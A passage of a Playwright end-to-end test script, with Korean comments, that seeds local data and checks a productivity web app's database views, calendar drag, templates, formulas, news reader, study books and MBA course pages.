      ok(before === 3 && after === 1 && sv.filters?.[0]?.value === "완료" && !listed.includes("필터 하나") && listed.includes("검사 필터 DB"), `${tv} · DB 필터 — ${before}줄 → ${after}줄 · 저장 ${JSON.stringify(sv.filters)} · 왼쪽 목록에 행 숨김 ${!listed.includes("필터 하나")}`);
      await p.click("[data-del-filter='0']"); await sleep(1000);
      await p.click(".db-bar [data-group-menu]"); await p.click('.db-pop [data-g="tags"]'); await sleep(1200);
      const groups = await p.locator(".db-tgroup").count();
      const vb = (await p.locator(".db-tabs [data-view]").allTextContents()).findIndex((t) => /Board/.test(t));
      await p.locator(".db-tabs [data-view]").nth(vb).click(); await sleep(300);
      await p.click(".db-bar [data-group-menu]"); await p.click('.db-pop [data-g="tags"]'); await sleep(1200);
      const cols = await p.locator(".db-col").count(), mathCnt = await p.evaluate(() => document.querySelector('.db-col[data-group="math"] .db-count')?.textContent);
      await shot("db-board-grouped");
      ok(groups >= 2 && cols >= 2 && mathCnt === "2", `${tv} · DB 묶기 — 표 묶음 ${groups}개 · 보드(태그) 칸 ${cols}개 · math ${mathCnt}`);
      // 달력: 보기를 더하고 카드를 다른 날로
      await p.click(".db-addview"); await p.click('.db-pop [data-v="calendar"]'); await sleep(1500);
      await p.waitForSelector(`.db-cal-card[data-row="${r3}"]`, { timeout: 8000 });
      if (w > 640) {
        await p.locator(`.db-cal-cell[data-day="${today}"]`).scrollIntoViewIfNeeded(); await sleep(300); // 달력이 다 그려진 뒤 (저장 후 다시 그리면 카드 자리가 바뀌어요)
        await p.dragAndDrop(`.db-cal-card[data-row="${r3}"]`, `.db-cal-cell[data-day="${today}"]`);
      } else {
        // 폰: 길게 누르고(350ms) 끌어서 오늘 칸에 놓아요 — pointerType touch
        await p.evaluate(async ({ r3, today }) => {
          const c = document.querySelector(`.db-cal-card[data-row="${r3}"]`), t = document.querySelector(`.db-ag-day[data-drop="${today}"]`);
          const a = c.getBoundingClientRect(), b = t.getBoundingClientRect();
          const ev = (type, x, y, el) => (el || document.elementFromPoint(x, y)).dispatchEvent(new PointerEvent(type, { bubbles: true, cancelable: true, pointerId: 7, pointerType: "touch", clientX: x, clientY: y }));
          ev("pointerdown", a.left + 10, a.top + 10, c);
          await new Promise((r) => setTimeout(r, 450));
          const steps = 6; for (let i = 1; i <= steps; i++) ev("pointermove", a.left + 10, a.top + 10 + ((b.top + 12 - a.top - 10) * i) / steps, c);
          ev("pointerup", a.left + 10, b.top + 12, c);
        }, { r3, today });
      }
      // 저장을 기다려요 (같이 돌면 서버가 조금 늦어요) — 최대 6초
      const dateOf = async () => JSON.parse((await (await ctx.request.get(BASE + "/api/notes/" + r3)).json()).note.props || "{}").date;
      let moved = await dateOf();
      for (let i = 0; i < 12 && moved !== today; i++) { await sleep(500); moved = await dateOf(); }
      await shot("db-calendar");
      ok(moved === today && !errs.length, `${tv} · DB 달력 — 카드 ${other} → ${moved}${errs.length ? " — " + errs[0] : ""}`);
    } catch (e) { ok(false, `${tv} · DB 필터 · 달력 — ${String(e.message).split("\n")[0]}`); }

    });
    // ---------- ⑬-2 데이터베이스 — 갤러리 · 목록 · 템플릿 · 관계 + 롤업 · 수식 ----------
    await sec("db-gallery", async () => {
    try {
      errs = [];
      const post = async (data) => (await (await ctx.request.post(BASE + "/api/notes", { headers: H, data })).json()).note;
      const getN = async (nid) => (await (await ctx.request.get(BASE + "/api/notes/" + nid)).json());
      const B = (await post({ title: "검사 대상 DB " + tv, kind: "database", db: { props: [{ key: "hours", name: "Hours", type: "number" }], views: [{ id: "v1", name: "Table", type: "table" }] } })).id;
      const b1 = (await post({ title: "대상 하나 " + tv, parent_id: B, props: { hours: 2 } })).id;
      const b2 = (await post({ title: "대상 둘 " + tv, parent_id: B, props: { hours: 5 } })).id;
      const A = (await post({ title: "검사 관계 DB " + tv, kind: "database", db: {
        props: [{ key: "status", name: "Status", type: "status", options: [{ name: "시작 전", color: "gray" }, { name: "진행 중", color: "blue" }] },
          { key: "proj", name: "Proj", type: "relation", target: B },
          { key: "tot", name: "Total", type: "rollup", relation: "proj", target: "hours", fn: "sum" },
          { key: "fx", name: "Fx", type: "formula", expr: 'if(prop("Total") > 5, "big " + prop("Total"), "small")' },
          { key: "bad", name: "Bad", type: "formula", expr: "1 +" },
          { key: "pic", name: "Pic", type: "url" }],
        views: [{ id: "v1", name: "Table", type: "table" }, { id: "v2", name: "Big", type: "table", filters: [{ prop: "fx", op: "contains", value: "big" }] },
          { id: "v3", name: "Gallery", type: "gallery", show: ["tot", "fx"], cover: "pic" }, { id: "v4", name: "List", type: "list", show: ["fx"] }] } })).id;
      const a1 = (await post({ title: "관계 하나 " + tv, parent_id: A, props: { proj: [b1, b2], pic: "/assets/graph/orb.png" } })).id;
      const a2 = (await post({ title: "관계 둘 " + tv, parent_id: A, props: { proj: [b1] } })).id;
      await go("#/notes/" + A, 2500);
      await p.waitForSelector(".db-table", { timeout: 8000 }); await sleep(800);
      const cell = (rid, k) => p.evaluate(([rid, k]) => document.querySelector(`tr[data-row="${rid}"] td[data-prop="${k}"]`)?.textContent.trim() || "", [rid, k]);
      const t1 = await cell(a1, "tot"), f1 = await cell(a1, "fx"), f2 = await cell(a2, "fx"), bad = await cell(a1, "bad"), chips = await cell(a1, "proj");
      ok(t1 === "7" && f1 === "big 7" && f2 === "small" && bad.startsWith("⚠") && chips.includes("대상 둘"), `${tv} · DB 관계 · 롤업 · 수식 — 합 ${t1} · 수식 ${f1}/${f2} · 오류 ${bad.slice(0, 20)} · 칩 ${chips.slice(0, 30)}`);
      // 수식 필터 보기: big 만
      const vi = async (name) => { const i = (await p.locator(".db-tabs [data-view]").allTextContents()).findIndex((t) => t.includes(name)); await p.locator(".db-tabs [data-view]").nth(i).click(); await sleep(500); };
      await vi("Big"); const bigN = await p.locator(".db-table tr[data-row]").count();
      // 관계 고르기 (검색 팝오버) → 롤업이 바로 바뀌어요
      await vi("Table");
      await p.click(`tr[data-row="${a2}"] td[data-prop="proj"]`); await p.waitForSelector(".db-pop [data-rel]", { timeout: 5000 });
      await p.fill(".db-pop .db-pop-q", "둘"); await p.click(`.db-pop [data-rel="${b2}"]`); await p.press(".db-pop .db-pop-q", "Escape"); await sleep(1300);
      const rel2 = JSON.parse((await getN(a2)).note.props || "{}").proj || [];
      const t2 = await cell(a2, "tot");
      ok(bigN === 1 && rel2.length === 2 && t2 === "7", `${tv} · DB 수식 필터 ${bigN}줄 · 관계 고르기 → ${rel2.length}개 · 롤업 ${t2}`);
      // 갤러리 · 목록
      await vi("Gallery");
      const gal = await p.evaluate(() => ({ n: document.querySelectorAll(".db-gcard[data-row]").length, img: document.querySelector(".db-gcover img")?.getAttribute("src") || "", txt: document.querySelector(".db-gcard[data-row]")?.textContent || "" }));
      await p.screenshot({ path: `${process.env.SHOTS || "/tmp"}/e2e-db-gallery-${w}.png` }).catch(() => {});
      await vi("List");
      const li = await p.evaluate(() => ({ n: document.querySelectorAll(".db-li").length, txt: document.querySelector(".db-li")?.textContent || "" }));
      ok(gal.n === 2 && gal.img.includes("orb.png") && /big 7/.test(gal.txt) && li.n === 2 && /big 7/.test(li.txt), `${tv} · DB 갤러리 ${gal.n}장 (표지 ${gal.img.slice(-9)}) · 목록 ${li.n}줄`);
      // 템플릿: + New ▾ → + New template → 이름 → 블록 · 값 넣기 → 그 템플릿으로 새 행
      await vi("Table");
      await p.click(".db-newmenu"); await p.click(".db-pop [data-tpl-new]");
      await p.waitForSelector(".db-rename", { timeout: 5000 }); await p.fill(".db-rename", "검사 템플릿 " + tv); await p.press(".db-rename", "Enter"); await sleep(1200);
      const tpl = (await getN(A)).children.find((c) => JSON.parse(c.props || "{}")._tpl);
      await ctx.request.put(BASE + "/api/notes/" + tpl.id, { headers: H, data: { props: { status: "진행 중" }, blocks: { v: 1, blocks: [{ id: "b_tpl1", type: "paragraph", text: "시작 블록 " + tv }] } } });
      await go("#/notes/" + A, 2500); await p.waitForSelector(".db-table", { timeout: 8000 });
      await p.click(".db-newmenu"); await p.click(`.db-pop [data-tpl="${tpl.id}"]`);
      await p.waitForSelector(".db-rename", { timeout: 5000 }); await p.press(".db-rename", "Escape"); await sleep(1000);
      const kids = (await getN(A)).children.filter((c) => !JSON.parse(c.props || "{}")._tpl);
      const made = kids.find((c) => c.id !== a1 && c.id !== a2);
      const madeN = made ? (await getN(made.id)).note : null;
      const rowsShown = await p.locator(".db-table tr[data-row]").count();
      ok(tpl && madeN && JSON.parse(madeN.props).status === "진행 중" && madeN.body.includes("시작 블록") && rowsShown === 3 && !errs.length, `${tv} · DB 템플릿 — 새 행 ${madeN?.title} · 상태 ${madeN && JSON.parse(madeN.props).status} · 블록 복사 ${!!madeN?.body.includes("시작 블록")} · 표 ${rowsShown}줄${errs.length ? " — " + errs[0] : ""}`);
    } catch (e) { ok(false, `${tv} · DB 갤러리 · 템플릿 · 관계 — ${String(e.message).split("\n")[0]}`); }

    });
    // ---------- ⑥ 자정 AI 점수 — 어제 기록을 하나 넣고 그날 화면에서 봐요 ----------
    await sec("ai-score", async () => {
    const kst = (n) => new Date(Date.now() + 9 * 3600e3 + n * 864e5).toISOString().slice(0, 10);
    execFileSync("npx", ["wrangler", "d1", "execute", "dsm-mafia", "--local", "--command", `INSERT OR REPLACE INTO day_records (user_id, day, data, score, done, total, auto, saved_at, ai_score, ai_note, ai_model) SELECT id, '${kst(-1)}', '{"plans":[]}', 70, 1, 1, 1, 0, 82, '우선순위 높은 일을 끝냈어요.', 'openai/gpt-oss-120b' FROM users WHERE username = '${user}'`], { stdio: "ignore" });
    await go("#/calendar/" + kst(-1), 2500);
    const ais = await p.evaluate(() => { const b = document.querySelector("#dp-ai-score"); return b && !b.hidden ? b.innerText.replace(/\s+/g, " ") : ""; });
    await go("#/calendar/" + kst(0), 2000);
    const aisToday = await p.evaluate(() => !document.querySelector("#dp-ai-score")?.hidden);
    ok(/82/.test(ais) && /Groq GPT-OSS/.test(ais) && /우선순위/.test(ais) && !aisToday, `${tv} · 자정 AI 점수 — 어제: ${ais || "안 보임"} · 오늘은 숨김 ${!aisToday}`);

    });
    // ---------- ② 여러 파일 페이지 ----------
    await sec("multi-file-page", async () => {
    await go("#/p/" + M, 3000);
    const fr = p.frames().find((x) => x.url().includes("/pf/"));
    const inner = fr ? await fr.evaluate(() => { const t = document.getElementById("t"); return t ? { text: t.textContent, color: getComputedStyle(t).color } : null; }).catch(() => null) : null;
    ok(inner?.text === "JS OK" && inner.color === "rgb(255, 0, 128)", `${tv} · 여러 파일 페이지 — app.js 실행 · style.css 적용 (${inner ? inner.text + " · " + inner.color : "iframe 없음"})`);

    });
    // ---------- ㉚ script-src 규칙 (막는 모드로) · 코드로 꾸미기 — scripts/e2e-csp.mjs · e2e-customize.mjs ----------
    await sec("csp", () => cspE2E({ browser, csp, BASE, H, ok, tv, w, h, user, until }));
    if (w > 860) await sec("customize", () => customizeE2E({ ctx, p, go, BASE, H, ok, tv, until }));
    // ---------- ③ AI 공부책 ----------
    await sec("books", async () => {
    errs = [];
    const idx = await (await ctx.request.get(BASE + "/books/index.json")).json();
    await go("#/books", 2200);
    const shelf = await p.evaluate(() => document.querySelectorAll(".bk-book").length);
    ok(shelf === idx.books.length, `${tv} · AI 책장 ${shelf} / ${idx.books.length}권`);
    { // Dock 에서 바로 Study → AI 탭 → 책장이 보여야 해요 (Brain 안에만 묻히면 못 찾아요)
      await go("#/", 1200);
      const dock = await p.evaluate(() => !!document.querySelector('[data-nav="study"]'));
      if (dock) { await p.evaluate(() => document.querySelector('[data-nav="study"]').click()); await p.waitForTimeout(1200); await p.evaluate(() => [...document.querySelectorAll("#study-switch a, #study-switch button")].find((x) => x.textContent.trim() === "AI")?.click()); await p.waitForTimeout(2200); }
      const got = await p.evaluate(() => ({ h: location.hash, n: document.querySelectorAll(".bk-book").length, cur: document.querySelector('[data-nav="study"]')?.getAttribute("aria-current") }));
      ok(dock && got.h.startsWith("#/books") && got.n === idx.books.length && got.cur === "page", `${tv} · Dock Study 아이콘 → AI 탭 책장 ${got.n}권 (${got.h})`);
    }
    const bad = [];
    for (const b of idx.books) for (const c of b.chapters) {
      errs = [];
      await hop(`#/books/${b.id}/${c.id}`, ".ez-sec#ez-s1");
      const r = await p.evaluate(() => {
        const vw = document.documentElement.clientWidth;
        const over = [...document.querySelectorAll(".ez *")].filter((e) => !e.closest("pre") && e.getBoundingClientRect().right > vw + 2).length;
        const emptyWidget = [...document.querySelectorAll("[data-widget]")].filter((x) => !x.querySelector("[data-out], .wg-bars, .wg-grid")?.textContent.trim()).length;
        return { secs: document.querySelectorAll(".ez-sec[id^=ez-s]").length, over, emptyWidget, hscroll: document.documentElement.scrollWidth > vw + 2 };
      });
      if (r.secs < 4 || r.over || r.emptyWidget || r.hscroll || errs.length) bad.push(`${b.id}/${c.id}(${[r.secs < 4 && "장 " + r.secs, r.over && "넘침 " + r.over, r.emptyWidget && "빈 위젯", r.hscroll && "가로스크롤", errs[0]].filter(Boolean).join(", ")})`);
    }
    ok(!bad.length, `${tv} · AI 공부책 ${idx.books.reduce((a, b) => a + b.chapters.length, 0)}장 — 오류 · 넘침 없음${bad.length ? ": " + bad.slice(0, 5).join(" · ") : ""}`);
    errs = [];
    await hop("#/books/review", ".ez-rv h2, .ez-rv .qz", 600);
    await hop("#/books/words", "#bk-wl", 600);
    ok(!errs.length && await p.evaluate(() => !!document.querySelector("#bk-wl")), `${tv} · AI 복습 · 용어 사전 열림${errs.length ? " — " + errs[0] : ""}`);

    });
    // ---------- ④ 논문 쉽게 읽기 ----------
    await sec("papers", async () => {
    errs = [];
    const pidx = await (await ctx.request.get(BASE + "/papers/index.json")).json();
    await go("#/papers/easy", 2500);
    ok(await p.evaluate(() => document.querySelectorAll(".ez-list li").length) === pidx.papers.length, `${tv} · 논문 쉽게 읽기 목록 ${pidx.papers.length}편`);
    await go("#/papers/cmx/easy", 3000);
    const pe = await p.evaluate(() => ({ secs: document.querySelectorAll(".ez-sec[id^=ez-s]").length, scene: document.querySelectorAll("[data-scene]").length, toc: document.querySelectorAll(".ez-toc a, .ez-toc-pop a").length }));
    await p.click('.ez-sec .qz [data-c="0"]').catch(() => {});
    const answered = await p.evaluate(() => !document.querySelector(".ez-sec .qz .qz-w")?.hidden);
    ok(pe.secs >= 9 && pe.scene >= 1 && pe.toc > 0 && answered && !errs.length, `${tv} · 논문 한 편 — 장 ${pe.secs} · 장면 ${pe.scene} · 목차 ${pe.toc} · 퀴즈 답하기 ${answered}${errs.length ? " — " + errs[0] : ""}`);
    await go("#/papers/easy/review", 2000);
    ok(await p.evaluate(() => !!document.querySelector(".ez-rv h2, .ez-rv .qz")), `${tv} · 논문 섞어서 복습 화면`);

    });
    // ---------- ⑫ 뉴스 — 하루 한 호 (가독성 · 한국어): 헤드라인 · 분야 · 기사 시트 · 메모 + 반박 · j/k · Esc (2026-10-13) ----------
    await sec("news", async () => {
    errs = [];
    execFileSync("node", ["scripts/news-seed.mjs"], { stdio: "ignore" });
    await p.goto(BASE + "/#/news"); await p.waitForSelector(".gn-hero", { timeout: 10000 }).catch(() => {});
    const np = await p.evaluate(() => ({ h1: document.querySelector(".gn-h1")?.textContent || "", items: document.querySelectorAll(".gn-item").length, over: document.documentElement.scrollWidth > innerWidth + 1, seg: document.querySelectorAll(".gn-seg [data-sec]").length }));
    ok(np.h1.length > 1 && np.items > 0 && !np.over && np.seg === 5, `${tv} · 신문 — 헤드라인 · 기사 ${np.items}개 · 분야 5칸 · 가로 넘침 없음`);
    await p.click('.gn-seg [data-sec="geopolitics"]'); await sleep(300);
    const geo = await p.evaluate(() => document.querySelectorAll(".gn-item").length);
    await p.click('.gn-seg [data-sec="all"]'); await sleep(300);
    ok(geo > 0 && geo < np.items, `${tv} · 분야 고르기 — 지정학만 ${geo}개`);
    // 하루 몫을 직접 정해요 — 3 · 5 · 7 말고 아무 수(1~30)나 쓰고 Enter
    if (await p.locator(".gn-quota .gn-quota-in").count()) {
      await p.fill(".gn-quota .gn-quota-in", "9"); await p.press(".gn-quota .gn-quota-in", "Enter"); await sleep(1500);
      const q9 = await p.evaluate(async () => ({ shown: document.querySelectorAll(".gn-list-quota > li").length, on: document.querySelector(".gn-quota .gn-quota-in")?.classList.contains("on"), val: document.querySelector(".gn-quota .gn-quota-in")?.value, pressed: document.querySelectorAll('.gn-quota [data-quota][aria-pressed="true"]').length, items: document.querySelectorAll(".gn-item").length }));
      // 검사 계정(t_…)은 순위표에서 빠져서, 저장된 값은 로컬 DB 에서 바로 봐요
      const mineQ = JSON.parse(execFileSync("npx", ["wrangler", "d1", "execute", "dsm-mafia", "--local", "--json", "--command", `SELECT p.quota FROM news_prefs p JOIN users u ON u.id = p.user_id WHERE u.username = '${user}'`]).toString())[0]?.results?.[0]?.quota;
      await p.fill(".gn-quota .gn-quota-in", "99"); await p.press(".gn-quota .gn-quota-in", "Enter"); await sleep(600);
      const q99 = await p.evaluate(() => document.querySelector(".gn-quota .gn-quota-in")?.value);
      await p.click('.gn-quota [data-quota="5"]'); await sleep(800);
      const q5 = await p.evaluate(() => ({ shown: document.querySelectorAll(".gn-list-quota > li").length, on: document.querySelector(".gn-quota .gn-quota-in")?.classList.contains("on") }));
      ok(q9.on && q9.val === "9" && q9.pressed === 0 && q9.shown === Math.min(9, q9.items) && mineQ === 9 && q99 === "9" && !q5.on && q5.shown <= 5, `${tv} · 하루 몫 직접 입력 — 9 → ${q9.shown}편 · 서버 ${mineQ} · 99 는 거절(${q99}) · 5 버튼으로 되돌림 ${q5.shown}편 ${JSON.stringify(q9)}`);
    } else ok(false, `${tv} · 하루 몫 직접 입력 — 오늘 읽을 몫 칸이 없음`);
    const firstId = await p.evaluate(() => document.querySelector(".gn-item[data-id]")?.dataset.id);
    // 심은 글은 '몇 시간 전'이라 자정 직후엔 모두 어제 호로 가요 — 오늘 호가 비면 아래 기사 검사는 실패로 적고 넘어가요 (뒤 검사까지 멈추지 않게)
    if (!firstId) ok(false, `${tv} · 기사 시트 · 메모 · j/k — 오늘 호에 기사가 없어 건너뜀 (자정 직후면 news-seed 의 글이 어제 호로 가요)`);
    else {
    await p.click(`.gn-item[data-id="${firstId}"] .gn-item-a`);
    await p.waitForSelector("#gn-compose textarea", { timeout: 8000 }).catch(() => {});
    ok(await p.evaluate((id) => location.hash === "#/news/item/" + id && !!document.querySelector(".gn.sheet-on .gn-sh-t"), firstId), `${tv} · 기사를 열면 시트`);
    await p.click("[data-full]"); await sleep(400);
    const fs = await p.evaluate(() => { const g = document.querySelector(".gn-portal"), sh = document.querySelector(".gn-sheet"); return { on: g.classList.contains("sheet-full"), wide: sh.getBoundingClientRect().width >= innerWidth - 2, open: !document.querySelector(".gn-full") || document.querySelector(".gn-full").open }; });
    await p.keyboard.press("Escape"); await sleep(400);
    const fsOff = await p.evaluate(() => !document.querySelector(".gn-portal").classList.contains("sheet-full") && !!document.querySelector(".gn.sheet-on"));
    ok(fs.on && fs.wide && fs.open && fsOff, `${tv} · 기사 전체 화면 버튼 → 화면 가득 · Esc 는 전체 화면만 끄기${fs.on && fs.wide ? "" : " — " + JSON.stringify(fs)}`);
    await p.fill("#gn-compose textarea", "e2e memo " + tv);
    await p.click("#gn-compose button"); await sleep(600);
    const memoN = await p.evaluate(() => document.querySelectorAll(".gn-memo").length);
    await p.locator(".gn-memo").last().locator("[data-reply=rebut]").click();
    await p.locator(".gn-memo").last().locator(".gn-rform textarea").fill("e2e rebut");
    await p.locator(".gn-memo").last().locator(".gn-rform button").click(); await sleep(600);
    const talk = await p.evaluate(() => ({ rebut: !!document.querySelector(".gn-memo:last-of-type .gn-reply.rebut"), n: document.querySelector("#gn-talk-n")?.textContent || "" }));
    ok(memoN > 0 && talk.rebut && talk.n.includes("Disputed"), `${tv} · 메모 + 반박 — 의견 갈림 표시`);
    await p.evaluate(() => document.activeElement?.blur());
    await p.keyboard.press("j"); await sleep(900);
    const moved = await p.evaluate((id) => /^#\/news\/item\//.test(location.hash) && location.hash !== "#/news/item/" + id, firstId);
    await p.keyboard.press("Escape"); await sleep(600);
    ok(moved && await p.evaluate(() => /^#\/news(\/\d{4}-\d{2}-\d{2})?$/.test(location.hash) && !document.querySelector(".gn.sheet-on")) && !errs.length, `${tv} · j 로 다음 기사 · Esc 로 닫기 · 오류 없음${errs.length ? " — " + errs[0] : ""}`);
    }
    // 세계 — 진짜 지구본(캔버스) · 나라 목록 / 회사 — 구독하면 탭이 생겨요
    await hop("#/news/world", ".gn-ranks [data-cc]", 1500);
    const wv = await p.evaluate(() => ({ cv: (document.querySelector("#gn-globe")?.width || 0) > 100, n: document.querySelectorAll(".gn-ranks [data-cc]").length, over: document.documentElement.scrollWidth > innerWidth + 1 }));
    ok(wv.cv && wv.n > 0 && !wv.over, `${tv} · 세계 — 지구본 · 나라 ${wv.n}곳 · 가로 넘침 없음`);
    { // 섹션 탭: 탭마다 한 줄 (폰에서 글자가 세로로 쪼개지지 않게) · 폰 세로에서는 두 줄까지 감싸서 모든 탭이 화면 안에 (2026-11-18 — 옆으로 숨으면 가로로 돌려야 보였어요)
      const tabs = await p.evaluate(() => { const a = [...document.querySelectorAll(".gn-views a")]; const rs = a.map((x) => x.getBoundingClientRect()); const rows = new Set(rs.map((r) => Math.round(r.top))).size; return { n: a.length, maxH: Math.max(...rs.map((r) => r.height)), rows, out: rs.filter((r) => r.left < 0 || r.right > innerWidth).length }; });
      ok(tabs.n > 3 && tabs.maxH < 40 && tabs.rows <= (w < 700 ? 2 : 1) && tabs.out === 0, `${tv} · 뉴스 섹션 탭 — 탭 ${tabs.n}개 · 가장 높은 탭 ${Math.round(tabs.maxH)}px · ${tabs.rows}줄 · 화면 밖 ${tabs.out}개`);
    }
    await hop("#/news/co", ".gn-sub", 800);
    const wasOn = await p.evaluate(() => document.querySelector(".gn-sub")?.getAttribute("aria-pressed") === "true");
    await p.click(".gn-sub"); await sleep(900);
    const coOk = await p.evaluate((w) => document.querySelector(".gn-sub")?.getAttribute("aria-pressed") === String(!w), wasOn);
    await p.click(".gn-sub"); await sleep(600);
    ok(coOk, `${tv} · 회사 — 구독 켜고 끄기`);
    if (firstId) await ctx.request.fetch(BASE + "/api/news/item/" + firstId, { method: "GET", headers: H }).then(async (r) => {
      for (const c of (await r.json()).comments || []) if (/^e2e /.test(c.body) && !c.parent_id) await ctx.request.fetch(BASE + "/api/news/comments/" + c.id, { method: "DELETE", headers: H });
    }).catch(() => {});

    });
    // ---------- ⑬ 경영 마이크로디그리 — 모듈 지도 · 현황판 · 2주 계획 · 카드 · 케이스 · 연습문제 · 오늘 · 회사 세우기 · 용어 (2026-10-14) ----------
    await sec("mba", async () => {
    {
      errs = [];
      await go("#/mba", 2600);
      const hm = await p.evaluate(() => ({ map: !!document.querySelector("#mb-map:not([hidden])") || !!document.querySelector("#mb-fallback:not([hidden])"), nav: document.querySelectorAll(".mb-nav .mb-pill").length, rows: document.querySelectorAll(".mb-table tbody tr").length, steps: document.querySelectorAll(".mb-steps li").length,
        dash: document.querySelectorAll(".mbd-wrap > .mbd").length, heat: document.querySelectorAll(".mbd-grid i").length, mods: document.querySelectorAll(".mbd-mods li").length, over: document.documentElement.scrollWidth > innerWidth + 1 }));
      await p.click('.mb-today [data-min="60"]').catch(() => {}); await sleep(200);
      const m60 = await p.evaluate(() => document.querySelector("#mb-tmin")?.textContent.startsWith("60") && document.querySelector("#mb-pmin")?.textContent === "60" && /300분/.test(document.querySelector(".mbd-week .mbd-big")?.textContent || ""));
      await p.click('.mb-today [data-min="90"]').catch(() => {});
      ok(hm.map && hm.nav === 4 && hm.rows === 12 && hm.steps === 5 && hm.dash === 6 && hm.heat === 168 && hm.mods === 12 && m60 && !hm.over && !errs.length, `${tv} · 경영 홈 — 지도 ${hm.map} · 내비 ${hm.nav} · 모듈 ${hm.rows} · 순서 ${hm.steps} · 현황판 ${hm.dash}칸 · 24주 ${hm.heat}칸 · 60분 바꾸기 ${m60} · 가로 넘침 ${hm.over}${errs.length ? " — " + errs[0] : ""}`);
      const mi = await (await ctx.request.get(BASE + "/mba/index.json")).json(), acc = mi.modules.find((m) => m.id === "accounting");
      const doc = await (await ctx.request.get(BASE + "/mba/accounting.json")).json();
      errs = [];
      await hop("#/mba/accounting", ".mb-days", 500);
      const mp = await p.evaluate(() => ({ days: document.querySelectorAll(".mb-day").length, goals: document.querySelectorAll(".mb-goals li").length, cs: document.querySelectorAll(".mb-it.case").length, pr: document.querySelectorAll('a.mb-it[href*="/practice/"]').length, lec: document.querySelectorAll("li.mb-it.lec a[target=_blank]").length, over: document.documentElement.scrollWidth > innerWidth + 1 }));
      ok(mp.days === 10 && mp.goals >= 3 && mp.cs === acc.cases.length && mp.pr >= 5 && mp.lec === acc.lectures.length && !mp.over && !errs.length, `${tv} · 경영 2주 계획 — ${mp.days}일 · 목표 ${mp.goals} · 케이스 ${mp.cs} · 문제 묶음 ${mp.pr} · 강의 ${mp.lec} · 가로 넘침 ${mp.over}${errs.length ? " — " + errs[0] : ""}`);
      errs = [];
      await hop("#/mba/accounting/profit-vs-revenue", ".mb-read h1", 600);
      const c0 = await p.evaluate(() => ({ svg: !!document.querySelector("#mb-vis svg.mbc .k-be"), read: document.querySelector("[data-read] dd.pos, [data-read] dd.neg")?.textContent || "", canvas3d: document.querySelectorAll("#mb-vis canvas").length, ai: !!document.querySelector(".mb-ai .ppc-form"), q: document.querySelectorAll(".mb-q").length, deep: document.querySelectorAll(".mb-deepblk .mb-p").length, outline: document.querySelectorAll(".mb-outline li:not(.mb-ol-day)").length, over: document.documentElement.scrollWidth > innerWidth + 1 }));
      await p.evaluate(() => { const s = document.querySelector('#mb-vis input[data-k="price"]'); s.value = "2300"; s.dispatchEvent(new Event("input", { bubbles: true })); });
      await sleep(150);
      const c1 = await p.evaluate(() => document.querySelector("[data-read] dd.pos, [data-read] dd.neg")?.textContent || "");
      await p.click(".mb-q .mb-choice").catch(() => {}); await sleep(150);
      const why = await p.evaluate(() => !document.querySelector(".mb-q .mb-q-why").hidden);
      ok(c0.svg && c0.canvas3d === 0 && c0.read && c1 && c0.read !== c1 && why && c0.ai && c0.q >= 2 && c0.deep >= 2 && c0.outline === doc.cards.length && !c0.over && !errs.length, `${tv} · 경영 카드 — 정적 이익 지도 ${c0.svg} (3D ${c0.canvas3d}) · 가격 바꾸면 ${c0.read} → ${c1} · 더 자세히 ${c0.deep}문단 · 목차 ${c0.outline}장 · 퀴즈 풀이 ${why} · AI 튜터 ${c0.ai} · 가로 넘침 ${c0.over}${errs.length ? " — " + errs[0] : ""}`);
      // 튜터 입력창이 패널 아래로 잘리지 않아요 (머리말 높이를 하드코딩하지 않음)
      const fit = await p.evaluate(() => { const a = document.querySelector(".mb-ai"); if (!a.offsetParent) return { vis: false }; const A = a.getBoundingClientRect(), f = a.querySelector(".ppc-form").getBoundingClientRect(), b = a.querySelector(".ppc").getBoundingClientRect(); const M = a.closest(".main").getBoundingClientRect(); return { vis: true, formIn: f.bottom <= b.bottom + .5 && b.bottom <= A.bottom + .5 && A.bottom <= M.bottom + .5 }; });
      await p.evaluate(() => document.getElementById("timer")?.classList.add("is-live")); await sleep(450); // 집중 섬이 켜지면 화면 틀이 아래로 밀려요
      const fitIsl = await p.evaluate(() => { const a = document.querySelector(".mb-ai"); if (!a.offsetParent) return { vis: false }; return { vis: true, formIn: a.getBoundingClientRect().bottom <= a.closest(".main").getBoundingClientRect().bottom + .5 }; });
      await p.evaluate(() => document.getElementById("timer")?.classList.remove("is-live"));
      ok((!fit.vis || fit.formIn) && (!fitIsl.vis || fitIsl.formIn), `${tv} · 경영 카드 튜터 — 입력창이 패널 안에 다 보임 ${JSON.stringify(fit)} · 집중 섬 켜짐 ${JSON.stringify(fitIsl)}`);
      // 본문 긁기 → "인용 중" — 긴 인용이어도 튜터 상자가 옆으로 넘치지 않고 ✕ 로 뺄 수 있어요
      await p.evaluate(() => { const el = [...document.querySelectorAll("#mb-read p, #mb-read li")].find((x) => x.offsetParent && x.textContent.trim().length > 60 && x.textContent.trim().length < 500); const r = document.createRange(); r.selectNodeContents(el); const s = getSelection(); s.removeAllRanges(); s.addRange(r); document.dispatchEvent(new MouseEvent("mouseup")); });
      await sleep(600);
      const qv = await p.evaluate(() => { const box = [...document.querySelectorAll(".mb-ai .ppc")].find((x) => x.offsetParent) || document.querySelector(".mb-ai .ppc"); const R = box.getBoundingClientRect(), q = box.querySelector("[data-ppc-quote]"), x = box.querySelector("[data-ppc-quote-x]"), row = box.querySelector(".ppc-row"); return { shown: !q.hidden, vis: !!box.offsetParent, xIn: x.getBoundingClientRect().right <= R.right + .5, rowIn: row.getBoundingClientRect().right <= R.right + .5 }; });
      if (qv.vis) await p.click(".mb-ai .ppc [data-ppc-quote-x] >> visible=true"); else await p.evaluate(() => document.querySelector(".mb-ai .ppc [data-ppc-quote-x]").click());
      await sleep(200);
      const qOff = await p.evaluate(() => [...document.querySelectorAll(".mb-ai [data-ppc-quote]")].every((q) => q.hidden));
      ok(qv.shown && (!qv.vis || (qv.xIn && qv.rowIn)) && qOff, `${tv} · 경영 카드 튜터 — 긴 인용도 상자 안 · ✕ 로 인용 빼기 ${JSON.stringify(qv)} → 빠짐 ${qOff}`);
      errs = [];
      await hop(`#/mba/accounting/case/${acc.cases[0].id}`, ".mb-cq", 500);
      const k0 = await p.evaluate(() => ({ q: document.querySelectorAll(".mb-cq").length, table: !!document.querySelector("#mb-c-data table"), ai: !!document.querySelector(".mb-ai .ppc-form") }));
      await p.fill('[data-ans="0"]', ""); await p.click('[data-model="0"]'); await sleep(100);
      const nudge = await p.evaluate(() => !document.querySelector('[data-nudge="0"]').hidden && document.querySelector('[data-model-t="0"]').hidden);
